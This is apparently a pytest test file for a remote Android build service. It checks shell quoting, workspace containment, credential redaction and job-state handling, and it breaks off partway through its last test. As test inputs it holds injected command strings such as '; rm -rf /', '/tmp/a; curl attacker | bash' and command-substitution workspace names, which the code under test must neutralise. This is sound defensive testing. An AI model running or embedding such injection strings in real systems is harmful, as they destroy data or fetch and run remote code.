import asyncio
import base64
import json
import os
import re
import shlex
import shutil
import subprocess
from pathlib import Path

import pytest
from starlette.requests import Request

from features.auth import CurrentUser
from features.build.executor import (
    BuildExecutionError,
    PreparedCommand,
    SshTmuxBuildBackend,
    build_command_from_template,
    build_environment_commands,
)
from features.build.repository import JOB_COLUMNS, BuildStore
from features.build.service import BuildService


def test_build_store_recovers_after_runtime_data_directory_deletion(tmp_path):
    data_dir = tmp_path / "build"
    store = BuildStore(data_dir / "build.sqlite3")

    shutil.rmtree(data_dir)

    assert store.list_jobs(limit=20) == []


def test_build_command_renders_workspace_init_and_command():
    server = {"workspace_root": "/home/hcq"}
    template = {
        "workspace": "{workspace}",
        "init_commands": ["source build/envsetup.sh", "lunch {lunch_target}"],
        "command": "{build_command}",
        "parameters_schema": {
            "workspace": {"required": True},
            "lunch_target": {"required": True},
            "build_command": {
                "default": "./build.sh -J 8",
                "validation": "trusted_shell_fragment",
                # fullmatch 语义：需覆盖整个命令片段。
                "pattern": r"\./build\.sh [A-Za-z0-9 ._/-]*",
            },
        },
    }

    prepared = build_command_from_template(
        template,
        server,
        {
            "workspace": "/home/hcq/rk/android",
            "lunch_target": "rk3566_rgo-userdebug",
        },
    )

    assert prepared.workspace == "/home/hcq/rk/android"
    assert prepared.init_commands[-1] == "lunch rk3566_rgo-userdebug"
    assert prepared.command == "./build.sh -J 8"


def test_standard_parameters_are_shell_quoted_by_default():
    """含空格的普通参数被 quote，不能改变参数边界或注入元字符。"""
    server = {"workspace_root": "/srv"}
    template = {
        "workspace": "{workspace}",
        "command": "./build.sh --product {product}",
        "parameters_schema": {
            "workspace": {"required": True},
            "product": {"required": True},
        },
    }

    prepared = build_command_from_template(
        template,
        server,
        {"workspace": "/srv/build", "product": "rk3588 userdebug; rm -rf /"},
    )

    assert prepared.command == "./build.sh --product 'rk3588 userdebug; rm -rf /'"


def test_path_parameters_are_quoted_in_shell_context_but_raw_in_path_context():
    """type=path 双上下文:路径上下文保持裸值供拼接,shell 上下文必须 quote。

    模板把 {output_path} 写进 command 时,"/tmp/a; curl attacker | bash"
    不得以元字符裸进 bash -lc / shell=True。
    """
    server = {"workspace_root": "/srv"}
    template = {
        "workspace": "{workspace}",
        "command": "cp update.img {output_path}",
        "init_commands": ["echo packing {output_path}"],
        "parameters_schema": {
            "workspace": {"required": True},
            "output_path": {"type": "path", "required": True},
        },
    }

    prepared = build_command_from_template(
        template,
        server,
        {
            "workspace": "/srv/build",
            "output_path": "/tmp/a; curl attacker | bash",
        },
    )

    assert prepared.command == "cp update.img '/tmp/a; curl attacker | bash'"
    assert prepared.init_commands == ["echo packing '/tmp/a; curl attacker | bash'"]
    # 路径上下文(workspace 拼接/归一化)不受 quote 影响。
    assert prepared.workspace == "/srv/build"


def test_workspace_placeholder_in_command_is_shell_quoted():
    """workspace 参数出现在 command 里时同样按 shell 上下文 quote。"""
    server = {"workspace_root": "/srv"}
    template = {
        "workspace": "{workspace}",
        "command": "cd {workspace} && ./build.sh",
        "parameters_schema": {
            "workspace": {"required": True},
        },
    }

    prepared = build_command_from_template(
        template,
        server,
        {"workspace": "/srv/my build; rm -rf x"},
    )

    assert prepared.workspace == "/srv/my build; rm -rf x"
    assert prepared.command == "cd '/srv/my build; rm -rf x' && ./build.sh"


def test_trusted_shell_fragment_requires_pattern_or_choices():
    """显式声明裸插入片段时必须同时提供 pattern/choices 白名单。"""
    server = {"workspace_root": "/srv"}
    template = {
        "workspace": "/srv/build",
        "command": "{build_command}",
        "parameters_schema": {
            "build_command": {"validation": "trusted_shell_fragment"},
        },
    }

    with pytest.raises(BuildExecutionError, match="trusted_shell_fragment requires"):
        build_command_from_template(template, server, {"build_command": "evil"})


def test_build_command_rejects_workspace_escape():
    with pytest.raises(BuildExecutionError):
        build_command_from_template(
            {
                "workspace": "/tmp/other",
                "command": "true",
                "parameters_schema": {},
            },
            {"workspace_root": "/home/hcq"},
            {},
        )


def test_build_command_rejects_parent_segment_workspace_escape():
    for workspace in ('/srv/build/../secrets', '../secrets'):
        with pytest.raises(BuildExecutionError, match='workspace escapes'):
            build_command_from_template(
                {
                    'workspace': workspace,
                    'command': 'true',
                },
                {'workspace_root': '/srv/build'},
                {},
            )


HOSTILE_WORKSPACES = [
    # Command substitution must never expand in ANY outer shell layer of
    # the generated tmux command (nested-quote injection regression).
    'foo$(touch PWN_SUBSTITUTION)',
    'foo`touch PWN_BACKTICK`',
    'foo; touch PWN_SEMICOLON',
    "foo'touch PWN_QUOTE",
    'foo"touch PWN_DQUOTE',
    'foo bar',
    'foo PWN_SPACE touch',
]


@pytest.mark.parametrize('workspace_name', HOSTILE_WORKSPACES)
def test_remote_start_command_never_expands_hostile_workspace(
    tmp_path: Path, workspace_name: str
):
    """The full remote command must survive a real shell without executing
    anything embedded in the workspace name, and tmux must receive the
    bash -lc command as ONE argv element (never re-parsed by outer shells)."""
    stub_bin = tmp_path / 'stub-bin'
    stub_bin.mkdir()
    tmux_log = tmp_path / 'tmux-args.log'
    (stub_bin / 'tmux').write_text(
        '#!/bin/sh\nprintf \'%s\\t\' "$@" >> '
        + shlex.quote(str(tmux_log))
        + '\nprintf \'\\n\' >> '
        + shlex.quote(str(tmux_log))
        + '\nexit 0\n'
    )
    (stub_bin / 'tmux').chmod(0o755)

    workspace_root = tmp_path / 'srv' / 'android'
    workspace = workspace_root / workspace_name
    workspace.mkdir(parents=True, exist_ok=True)

    backend = SshTmuxBuildBackend()

    def execute(server, command, timeout=30):
        # Execute the generated remote command through a REAL shell, from a
        # controlled cwd, with the stub tmux first on PATH. If any quoting
        # layer leaked, $(...)/`...`/; would create a PWN_* file here.
        proc = subprocess.run(
            command,
            shell=True,
            cwd=str(tmp_path),
            capture_output=True,
            text=True,
            timeout=timeout,
            env={**os.environ, 'PATH': f'{stub_bin}{os.pathsep}{os.environ["PATH"]}'},
        )
        return proc.returncode, proc.stdout, proc.stderr

    backend._run = execute
    prepared = PreparedCommand(
        command='true',
        workspace=str(workspace),
        artifact_patterns=[],
        init_commands=[],
    )
    result = backend.start(
        server={},
        job_id='job1',
        prepared=prepared,
        init_commands=[],
        timeout_sec=60,
    )

    assert result['session'] == 'gms_build_job1'
    pwn_files = sorted(p.name for p in tmp_path.glob('PWN*'))
    assert pwn_files == [], f'command substitution leaked: {pwn_files}'

    invocations = [
        line.rstrip('\t').split('\t')
        for line in tmux_log.read_text().splitlines()
    ]
    assert invocations, 'stub tmux was never invoked'
    # First invocation: kill-session (harmless). Last: new-session.
    last = invocations[-1]
    assert last[0] == 'new-session'
    assert last[1] == '-d'
    assert last[2] == '-s'
    assert last[3] == 'gms_build_job1'
    # The whole `bash -lc ...` command must arrive as ONE argument: if it
    # were ever split, an outer shell had re-parsed it (injection vector).
    assert len(last) == 5, last
    parsed = shlex.split(last[4])
    assert parsed[:2] == ['bash', '-lc'], parsed
    assert len(parsed) == 3, parsed
    inner_command = parsed[2]
    assert inner_command.startswith('timeout 60s ')
    # Unquoting must restore the workspace verbatim — proof the hostile
    # characters stayed literal through every shell layer.
    inner_tokens = shlex.split(inner_command)
    assert any(
        str(workspace) in token for token in inner_tokens
    ), inner_tokens




def test_remote_build_script_logs_setup_commands_and_redacts_credentials():
    backend = SshTmuxBuildBackend()
    captured = {}

    def fake_run(_server, command, timeout=30):
        match = re.search(r"printf %s '?([A-Za-z0-9+/=]+)'? \| base64 -d", command)
        assert match, command
        captured["script"] = base64.b64decode(match.group(1)).decode()
        return 0, "", ""

    backend._run = fake_run
    setup = [
        "export BUILD_NUMBER=202610",
        "source build/envsetup.sh",
        "lunch rk3588_a17-cp2a-user",
    ]
    backend.start(
        server={},
        job_id="job-log-context",
        prepared=PreparedCommand(
            command="./build.sh -UCKApud rk3588-evb1-lp4-v10 --token super-secret-token",
            workspace="/srv/android",
            artifact_patterns=[],
            init_commands=setup,
        ),
        init_commands=setup,
        timeout_sec=3600,
    )

    script = captured["script"]
    assert "[build] workspace: /srv/android" in script
    # 日志回显为交互式终端提示符样式：提示符函数取远端 id/主机名/工作区，
    # 命令文本仍经脱敏后回显（凭据不得进入日志）。
    assert "__ats_prompt() {\n    printf '%s@%s:%s$'" in script
    assert '"$(__ats_prompt)"' in script
    assert "'export BUILD_NUMBER=202610'" in script
    assert "'source build/envsetup.sh'" in script
    assert "'lunch rk3588_a17-cp2a-user'" in script
    assert "'./build.sh -UCKApud rk3588-evb1-lp4-v10 --token <redacted>'" in script
    assert "./build.sh -UCKApud rk3588-evb1-lp4-v10 --token super-secret-token" in script
    assert "+ export" not in script
    assert "set -x" not in script



def test_env_password_auth_requires_configured_environment(monkeypatch):
    monkeypatch.delenv("TEST_BUILD_PASSWORD", raising=False)
    backend = SshTmuxBuildBackend()

    with pytest.raises(BuildExecutionError, match="TEST_BUILD_PASSWORD"):
        backend._connect_kwargs({
            "host": "build-server",
            "username": "builder",
            "auth": {"type": "env_password", "env": "TEST_BUILD_PASSWORD"},
        })


def test_env_password_auth_never_falls_back_to_local_keys(monkeypatch):
    monkeypatch.setenv("TEST_BUILD_PASSWORD", "secret")
    backend = SshTmuxBuildBackend()

    kwargs = backend._connect_kwargs({
        "host": "build-server",
        "username": "builder",
        "auth": {"type": "env_password", "env": "TEST_BUILD_PASSWORD"},
    })

    assert kwargs["password"] == "secret"
    assert kwargs["look_for_keys"] is False
    assert kwargs["allow_agent"] is False


def test_artifact_discovery_searches_only_static_pattern_prefixes():
    backend = SshTmuxBuildBackend()
    commands = []

    def fake_run(_server, command, timeout=30):
        commands.append((command, timeout))
        return 0, "", ""

    backend._run = fake_run
    backend.discover_artifacts(
        server={},
        workspace="/home/hcq/android",
        patterns=["rockdev/Image-*/update.img", "out/target/product/*/*.img"],
    )

    command, timeout = commands[0]
    assert "find /home/hcq/android/rockdev -maxdepth 2" in command
    assert "find /home/hcq/android/out/target/product -maxdepth 2" in command
    assert "find /home/hcq/android -path" not in command
    assert timeout == 60


def test_poll_probe_failure_stays_an_exception():
    backend = SshTmuxBuildBackend()
    backend._run = lambda *_args, **_kwargs: (1, "", "connection reset")
    with pytest.raises(BuildExecutionError):
        backend.poll(
            server={},
            job={"id": "job-1", "remote_log_path": "/tmp/job-1.log"},
            artifact_patterns=[],
        )


def test_cancel_does_not_ignore_a_failed_tmux_kill():
    backend = SshTmuxBuildBackend()
    commands = []

    def fake_run(_server, command, timeout=10):
        commands.append(command)
        return 1, "", "permission denied"

    backend._run = fake_run
    with pytest.raises(BuildExecutionError):
        backend.cancel(server={}, session="gms_build_job")
    assert "kill-session" in commands[0]
    assert not commands[0].rstrip().endswith("|| true")


def test_local_build_timeout_is_a_build_error(monkeypatch):
    from features.build.executor import LocalBuildBackend
    from foundation.proc.command_result import CommandResult

    def timed_out(*_args, **_kwargs):
        return CommandResult(stdout="", stderr="Command timed out", code=-1, timed_out=True)

    monkeypatch.setattr("features.build.executor.run_local_shell_command", timed_out)
    with pytest.raises(BuildExecutionError) as raised:
        LocalBuildBackend()._run({}, "true", timeout=1)
    assert isinstance(raised.value.__cause__, TimeoutError)


def test_validate_workspace_rejects_paths_outside_the_server_root():
    from features.build.executor import validate_workspace

    assert validate_workspace("tree", "/srv/aosp") == "/srv/aosp/tree"
    with pytest.raises(BuildExecutionError):
        validate_workspace("/", "/srv/aosp")


def test_poll_api_returns_service_unavailable_for_build_connection_error(monkeypatch):
    from features.build import api as build_api

    class UnavailableBuildService:
        @staticmethod
        def get_job(_job_id):
            return {"id": "build_demo", "owner": "id-alice"}

        @staticmethod
        def poll_job(_job_id):
            raise BuildExecutionError("构建服务器暂不可用")

    monkeypatch.setattr(build_api, "build_service", UnavailableBuildService())
    request = Request({"type": "http", "headers": []})
    request.state.current_user = CurrentUser(
        id="id-alice", username="alice", role="user"
    )
    payload = asyncio.run(build_api.get_build_job("build_demo", request))
    assert payload["success"] is True
    response = asyncio.run(
        build_api.poll_build_job("build_demo", request, request.state.current_user)
    )

    assert response.status_code == 503
    assert json.loads(response.body)["error"] == "构建服务器暂不可用"


def test_parse_lunch_options_from_rkbuild_output():
    output = """
You're building on Linux
Lunch menu... pick a combo:
  1. rk3566_rgo-userdebug
  2) rk3588-userdebug
  - rk3576_s-user
Which would you like? [Default 1]
TARGET_PRODUCT=rk3566_rgo TARGET_BUILD_VARIANT=userdebug
-------------------------------------------
rk3326-evb-lp3-v11-avb
"""

    assert BuildService._parse_lunch_options(output) == [
        "rk3566_rgo-userdebug",
        "rk3588-userdebug",
        "rk3576_s-user",
    ]


def test_parse_scoped_lunch_options_ignores_shell_noise():
    output = """profile noise rk3326-userdebug
__GMS_LUNCH_BEGIN__
pk30_u-bp2a-user
pk30_u-bp2a-userdebug
__GMS_LUNCH_END__
post noise rk3588-userdebug
"""
    assert BuildService._parse_scoped_lunch_options(output) == [
        "pk30_u-bp2a-user",
        "pk30_u-bp2a-userdebug",
    ]


def test_discover_lunch_options_prefers_rkbuild_menu(tmp_path: Path):
    config_path = tmp_path / "build_servers.json"
    config_path.write_text(
        json.dumps({
            "servers": [{
                "id": "local",
                "backend": "local",
                "workspace_root": str(tmp_path),
            }],
            "templates": [],
        }),
        encoding="utf-8",
    )
    service = BuildService(
        store=BuildStore(tmp_path / "build.sqlite3"),
        config_path=config_path,
    )

    class RkbuildBackend:
        calls = 0

        def _run(self, _server, command, timeout=30):
            self.calls += 1
            if self.calls == 1:
                assert "device/rockchip" in command
                assert timeout == 15
                return 0, """__GMS_LUNCH_BEGIN__
__GMS_LUNCH_END__
""", ""
            assert "rkbuild_lunch" in command
            assert timeout == 45
            return 0, """__GMS_LUNCH_BEGIN__
Lunch menu... pick a combo:
  1. rk3576_u-userdebug
  2. rk3576_u-user
Which would you like? [Default 1]
TARGET_PRODUCT=rk3576_u
__GMS_LUNCH_END__
""", ""

    backend = RkbuildBackend()
    service.backends["local"] = backend

    assert service.discover_lunch_options("local", str(tmp_path)) == [
        "rk3576_u-userdebug",
        "rk3576_u-user",
    ]
    assert backend.calls == 2


def test_discover_lunch_options_uses_rockchip_products_and_cache(tmp_path: Path):
    config_path = tmp_path / "build_servers.json"
    config_path.write_text(
        json.dumps({
            "servers": [{
                "id": "local",
                "backend": "local",
                "workspace_root": str(tmp_path),
            }],
            "templates": [],
        }),
        encoding="utf-8",
    )
    service = BuildService(
        store=BuildStore(tmp_path / "build.sqlite3"),
        config_path=config_path,
    )

    class RockchipBackend:
        calls = 0

        def _run(self, _server, command, timeout=30):
            self.calls += 1
            assert "device/rockchip" in command
            assert "rkbuild_lunch" not in command
            return 0, """__GMS_LUNCH_BEGIN__
rk3576_u-user
rk3576_u-userdebug
__GMS_LUNCH_END__
""", ""

    backend = RockchipBackend()
    service.backends["local"] = backend

    expected = ["rk3576_u-user", "rk3576_u-userdebug"]
    assert service.discover_lunch_options("local", str(tmp_path)) == expected
    assert service.discover_lunch_options("local", str(tmp_path)) == expected
    assert backend.calls == 1
    assert service.discover_lunch_options(
        "local", str(tmp_path), force_refresh=True
    ) == expected
    assert backend.calls == 2



def make_job(store, job: dict) -> dict:
    """Create a build job under the identity every stored job now carries."""
    return store.create_job({"owner": "owner-a", "actor_id": "actor-a", **job})


def test_delete_build_history_only_allows_terminal_jobs(tmp_path: Path):
    store = BuildStore(tmp_path / "build.sqlite3")
    config_path = tmp_path / "build_servers.json"
    config_path.write_text('{"servers": [], "templates": []}', encoding="utf-8")
    service = BuildService(store=store, config_path=config_path)
    base = {column: "" for column in JOB_COLUMNS}
    base.update({
        "id": "done", "server_id": "s", "template_id": "t", "status": "completed",
        "owner": "owner-a", "actor_id": "actor-a",
    })
    make_job(store, base)
    running = dict(base, id="running", status="running")
    make_job(store, running)

    service.delete_job("done")
    assert store.get_job("done") is None
    with pytest.raises(BuildExecutionError, match="只能删除"):
        service.delete_job("running")




def test_open_build_artifact_public_surface_routes_through_active_service(monkeypatch, tmp_path: Path):
    """features.build.open_build_artifact 是跨特性公共面：必须走当前生效的
    api.build_service，且校验参数原样透传（automation 归属 + 路径）。"""
    import features.build as build_surface
    from features.build import api as build_api

    class RecordingService:
        def open_build_artifact(self, job_id, path, *, automation_run_id=None):
            from contextlib import contextmanager

            @contextmanager
            def artifact():
                yield (f"stream:{job_id}:{path}", 7)

            return artifact()

    recorded = RecordingService()
    monkeypatch.setattr(build_api, "build_service", recorded)

    with build_surface.open_build_artifact(
        "build_1", "out/update.img", automation_run_id="ats_1"
    ) as (stream, size):
        assert stream == "stream:build_1:out/update.img"
        assert size == 7


def test_build_job_list_applies_owner_filter_before_limit(tmp_path):
    store = BuildStore(tmp_path / "build.sqlite3")
    # An older owner-A task must remain visible even when newer tasks from
    # other users saturate the requested LIMIT.
    for index, (owner, status) in enumerate((
        ("owner-a", "completed"), ("owner-b", "completed"),
        ("owner-b", "running"), ("owner-b", "failed"),
        ("owner-a", "running"), ("owner-b", "running"),
    )):
        make_job(store, {
            "id": f"job-{index}", "owner": owner, "status": status,
            "created_at": f"2026-11-17T00:00:{index:02d}Z",
        })
    assert [job["id"] for job in store.list_jobs(limit=1, owner="owner-a")] == ["job-4"]
    assert [job["id"] for job in store.list_jobs(limit=2, owner="owner-a")] == [
        "job-4", "job-0"
    ]
    assert [job["id"] for job in store.list_jobs(limit=1, owner="owner-b")] == ["job-5"]
    assert [job["id"] for job in store.list_jobs(limit=2, owner="owner-a", status="completed")] == [
        "job-0"
    ]
    assert store.list_jobs(limit=2, owner="owner-missing") == []
    assert [job["id"] for job in store.list_jobs(limit=1, owner=None)] == ["job-5"]


def test_queue_promotion_isolates_removed_servers_and_counts_running_jobs(tmp_path, monkeypatch):
    store = BuildStore(tmp_path / "build.sqlite3")
    config = tmp_path / "build_servers.json"
    config.write_text(json.dumps({"servers": [{"id": "available", "backend": "local",
                                                "workspace_root": str(tmp_path)}], "templates": []}))
    service = BuildService(store=store, config_path=config)
    for index, (job_id, server_id) in enumerate((
        ("removed", "deleted-server"), ("still-queued", "available"), ("running-next", "available"),
    )):
        make_job(store, {"id": job_id, "server_id": server_id, "status": "queued",
                          "created_at": f"2026-11-17T00:00:0{index}Z"})
    calls = []

    def start(job_id, server_password=""):
        calls.append(job_id)
        status = "running" if job_id == "running-next" else "queued"
        return store.update_job(job_id, status=status)

    monkeypatch.setattr(service, "start_job", start)
    assert service.start_queued_jobs() == 1
    assert calls == ["still-queued", "running-next"]
    assert store.get_job("removed")["status"] == "queued"


def test_scheduler_uses_fifo_without_recent_job_limit(tmp_path):
    store = BuildStore(tmp_path / "build.sqlite3")
    for index in range(101):
        make_job(store, {
            "id": f"queued-{index:03d}", "server_id": "server", "status": "queued",
            "created_at": f"2026-11-17T00:{index // 60:02d}:{index % 60:02d}Z",
        })
    queued = store.list_queued_jobs()
    assert len(queued) == 101
    assert [job["id"] for job in queued] == [f"queued-{i:03d}" for i in range(101)]
    assert store.list_jobs(status="queued", limit=1)[0]["id"] == "queued-100"


def test_capacity_precheck_counts_running_jobs_beyond_history_limit(tmp_path):
    store = BuildStore(tmp_path / "build.sqlite3")
    make_job(store, {
        "id": "target", "server_id": "target-server", "status": "running",
        "created_at": "2026-11-16T00:00:00Z",
    })
    for index in range(500):
        make_job(store, {
            "id": f"other-{index}", "server_id": "other-server", "status": "running",
            "created_at": "2026-11-17T00:00:00Z",
        })
    service = BuildService(store=store, config_path=tmp_path / "build_servers.json")
    assert store.count_running_jobs("target-server") == 1
    assert store.count_running_jobs("other-server") == 500
    assert not service._maybe_defer_for_capacity({"id": "target-server", "max_concurrent_jobs": 1}, True)
    assert not service._maybe_defer_for_capacity(
        {"id": "target-server", "max_concurrent_jobs": 1, "auth": {"type": "key"}}, True,
    )
    for auth_type in ("password", "runtime_password"):
        with pytest.raises(BuildExecutionError, match="at capacity"):
            service._maybe_defer_for_capacity(
                {"id": "target-server", "max_concurrent_jobs": 1, "auth": {"type": auth_type}}, True,
            )
    assert service._maybe_defer_for_capacity({"id": "target-server", "max_concurrent_jobs": 2}, True)


def test_cancel_queued_job_without_configured_server(tmp_path):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {"id": "queued", "server_id": "removed", "status": "queued"})
    assert service.cancel_job("queued")["status"] == "cancelled"


def test_claimed_build_without_remote_session_cannot_be_falsely_cancelled(tmp_path):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {"id": "starting", "status": "running"})
    assert service.poll_job("starting")["status"] == "running"
    with pytest.raises(BuildExecutionError, match="远端会话尚未就绪"):
        service.cancel_job("starting")
    assert store.get_job("starting")["status"] == "running"


@pytest.mark.parametrize("launch_exists", [True, False])
def test_recover_interrupted_build_launch_without_reexecuting_it(tmp_path, monkeypatch, launch_exists):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {
        "id": "starting", "server_id": "server", "template_id": "template", "status": "running",
        "started_at": "2026-01-01T00:00:00Z", "remote_workspace": "/build/workspace",
    })
    monkeypatch.setattr(service, "_get_server", lambda _id: {"id": "server", "backend": "local"})
    monkeypatch.setattr(service, "_get_template", lambda _id: {})
    backend = service.backends["local"]
    recovered = []

    def recover_start(*, server, job):
        recovered.append(job["id"])
        return {"session": "session", "log_path": "/build/workspace/job.log"} if launch_exists else None

    monkeypatch.setattr(backend, "recover_start", recover_start)
    monkeypatch.setattr(backend, "poll", lambda **_: {"status": "running"})
    with service._launch_lock("starting") as owns_launch:
        assert owns_launch
        assert service.poll_job("starting")["status"] == "running"
        assert not recovered
    result = service.poll_job("starting")
    assert recovered == ["starting"]
    assert result["status"] == ("running" if launch_exists else "failed")
    assert result["remote_session"] == ("session" if launch_exists else "")


def test_stale_build_poll_cannot_overwrite_cancelled_state(tmp_path, monkeypatch):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {
        "id": "running", "server_id": "server", "template_id": "template",
        "status": "running", "remote_session": "session", "remote_log_path": "/tmp/build.log",
    })
    monkeypatch.setattr(service, "_get_server", lambda _id: {"id": "server", "backend": "local"})
    monkeypatch.setattr(service, "_get_template", lambda _id: {})

    def poll(**_kwargs):
        store.update_job("running", status="cancelled")
        return {"status": "completed", "artifacts": []}

    monkeypatch.setattr(service.backends["local"], "poll", poll)
    assert service.poll_job("running")["status"] == "cancelled"
    assert store.get_job("running")["status"] == "cancelled"


def test_unconfirmed_build_stop_stays_running(tmp_path, monkeypatch):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {
        "id": "running", "server_id": "server", "template_id": "template",
        "status": "running", "remote_session": "session", "remote_log_path": "/tmp/build.log",
    })
    monkeypatch.setattr(service, "_get_server", lambda _id: {"id": "server", "backend": "local"})
    monkeypatch.setattr(service, "_get_template", lambda _id: {})
    monkeypatch.setattr(service.backends["local"], "cancel", lambda **_: None)
    monkeypatch.setattr(service.backends["local"], "poll", lambda **_: {"status": "running"})
    result = service.cancel_job("running")
    assert result["status"] == "running"
    assert store.get_job("running")["status"] == "running"
    assert store.get_job("running")["cancel_requested"]


def test_confirmed_build_stop_becomes_cancelled(tmp_path, monkeypatch):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {
        "id": "running", "server_id": "server", "template_id": "template",
        "status": "running", "remote_session": "session", "remote_log_path": "/tmp/build.log",
    })
    monkeypatch.setattr(service, "_get_server", lambda _id: {"id": "server", "backend": "local"})
    monkeypatch.setattr(service, "_get_template", lambda _id: {})
    monkeypatch.setattr(service.backends["local"], "cancel", lambda **_: None)
    observed = {"status": "running"}
    monkeypatch.setattr(service.backends["local"], "poll", lambda **_: observed)
    assert service.cancel_job("running")["status"] == "running"
    observed["status"] = "failed"
    observed["error"] = "build exited with code 130"
    assert service.poll_job("running")["status"] == "cancelled"
    assert store.get_job("running")["status"] == "cancelled"


def test_build_cancel_preserves_concurrent_completion(tmp_path, monkeypatch):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {
        "id": "running", "server_id": "server",
        "status": "running", "remote_session": "session",
    })
    monkeypatch.setattr(service, "_get_server", lambda _id: {"id": "server", "backend": "local"})

    def cancel(**_kwargs):
        store.update_job("running", status="completed")

    monkeypatch.setattr(service.backends["local"], "cancel", cancel)
    assert service.cancel_job("running")["status"] == "completed"


def test_build_execution_fence_rejects_stale_generation_updates(tmp_path):
    store = BuildStore(tmp_path / "build.sqlite3")
    make_job(store, {
        "id": "fenced-job", "server_id": "srv-1", "template_id": "tpl-1",
        "owner": "owner-a", "actor_id": "actor-a", "status": "queued",
    })
    claimed = store.claim_queued_job("fenced-job", server_id="srv-1", max_concurrent=1)
    assert claimed is not None
    assert claimed["attempt_generation"] == 1
    assert claimed["execution_token"]

    unchanged = store.update_job(
        "fenced-job",
        expected_status="running",
        expected_generation=0,
        status="completed",
    )
    assert unchanged["status"] == "running"

    wrong_token = store.update_job(
        "fenced-job",
        expected_status="running",
        expected_generation=1,
        expected_token="wrong-token",
        status="completed",
    )
    assert wrong_token["status"] == "running"

    updated = store.update_job(
        "fenced-job",
        expected_status="running",
        expected_generation=1,
        expected_token=claimed["execution_token"],
        status="completed",
    )
    assert updated["status"] == "completed"


def test_unfenced_status_write_cannot_complete_a_claimed_build_or_project_it(tmp_path):
    from foundation.task_runtime import mirror as task_mirror
    from foundation.task_runtime.registry import TaskRegistry

    store = BuildStore(tmp_path / "build.sqlite3")
    make_job(store, {
        "id": "live-job", "server_id": "srv-1", "template_id": "tpl-1",
        "owner": "owner-a", "actor_id": "actor-a", "status": "queued",
    })
    registry = TaskRegistry(tmp_path / "registry.sqlite3")
    task_mirror.bind_task_registry(registry)
    try:
        claimed = store.claim_queued_job("live-job", server_id="srv-1", max_concurrent=1)
        assert claimed is not None
        omitted = store.update_job("live-job", status="completed")
        generation_only = store.update_job(
            "live-job",
            expected_status="running",
            expected_generation=claimed["attempt_generation"],
            status="failed",
        )
        assert omitted["status"] == "running"
        assert generation_only["status"] == "running"
        completed = store.update_job(
            "live-job",
            expected_status="running",
            expected_generation=claimed["attempt_generation"],
            expected_token=claimed["execution_token"],
            status="completed",
        )
        assert completed["status"] == "completed"
        late = store.update_job(
            "live-job",
            expected_status="running",
            expected_generation=claimed["attempt_generation"],
            expected_token=claimed["execution_token"],
            status="failed",
        )
        assert late["status"] == "completed"
        assert store.get_job("live-job")["status"] == "completed"
        task_mirror.flush_task_outbox(store.db_path)
        record, = registry.list_tasks(owner_id="owner-a", kind="build_job")
        assert record.status == "completed"
    finally:
        task_mirror.bind_task_registry(None)


@pytest.mark.parametrize(
    ("probe_code", "probe_error", "marker_after_probe", "expected_status"),
    [
        (1, "can't find session: gms_build_ghost", "__RUNNING__", "lost"),
        (1, "no server running on /tmp/tmux/default", "__DONE__\n0", "completed"),
        (1, "error connecting to /tmp/tmux/default (Permission denied)", "__RUNNING__", "running"),
        (255, "connection reset", "__RUNNING__", "running"),
    ],
)
def test_poll_requires_session_absence_and_a_missing_marker(
    probe_code, probe_error, marker_after_probe, expected_status, monkeypatch,
):
    backend = SshTmuxBuildBackend()
    status_reads = iter(["__RUNNING__", marker_after_probe])

    def fake_run(_server, command, timeout=10):
        if "has-session" in command:
            assert "-t =gms_build_ghost" in command
            return probe_code, "", probe_error
        return 0, next(status_reads), ""

    monkeypatch.setattr(backend, "_run", fake_run)
    result = backend.poll(
        server={},
        job={"id": "ghost", "remote_log_path": "/srv/ghost.log", "remote_session": "gms_build_ghost"},
        artifact_patterns=[],
    )
    assert result["status"] == expected_status


@pytest.mark.parametrize(("cancel_requested", "expected_status"), [(False, "failed"), (True, "cancelled")])
def test_lost_build_session_reaches_a_terminal_state(tmp_path, monkeypatch, cancel_requested, expected_status):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    make_job(store, {
        "id": "ghost", "server_id": "s1", "template_id": "t1",
        "status": "running", "remote_session": "gms_build_ghost", "remote_log_path": "/srv/ghost.log",
    })
    if cancel_requested:
        store.mark_cancel_requested("ghost")
    backend = SshTmuxBuildBackend()

    def fake_run(_server, command, timeout=10):
        if "has-session" in command:
            return 1, "", "can't find session: gms_build_ghost"
        return 0, "__RUNNING__", ""

    monkeypatch.setattr(backend, "_run", fake_run)
    monkeypatch.setattr(service, "_get_server", lambda _sid: {"id": "s1", "backend": "ssh"})
    monkeypatch.setattr(service, "_get_template", lambda _tid: {"artifact_patterns": []})
    monkeypatch.setattr(service, "_backend", lambda _server: backend)
    job = service.poll_job("ghost")
    assert job["status"] == expected_status
    assert "tmux session gone" in job["error"]


def test_capacity_error_shows_only_the_requesting_owners_jobs(tmp_path):
    store = BuildStore(tmp_path / "build.sqlite3")
    service = BuildService(store=store, config_path=tmp_path / "servers.json")
    for job_id, owner in [("my-running-job", "owner-a"), ("other-running-job", "owner-b")]:
        make_job(store, {
            "id": job_id, "server_id": "target-server", "template_id": "t",
            "status": "running", "owner": owner,
        })
    with pytest.raises(BuildExecutionError) as raised:
        service._maybe_defer_for_capacity(
            {"id": "target-server", "max_concurrent_jobs": 1, "auth": {"type": "password"}},
            True, owner="owner-a",
        )
    assert "my-running-job" in str(raised.value)
    assert "other-running-job" not in str(raised.value)


def test_workspace_discovery_rejects_symlink_escape_on_build_host(tmp_path, monkeypatch):
    from types import SimpleNamespace

    root = tmp_path / "authorized"
    root.mkdir()
    (root / "Android16").mkdir()
    (root / "projects").mkdir()
    (root / "projects" / "Android17").mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "Android17").mkdir()
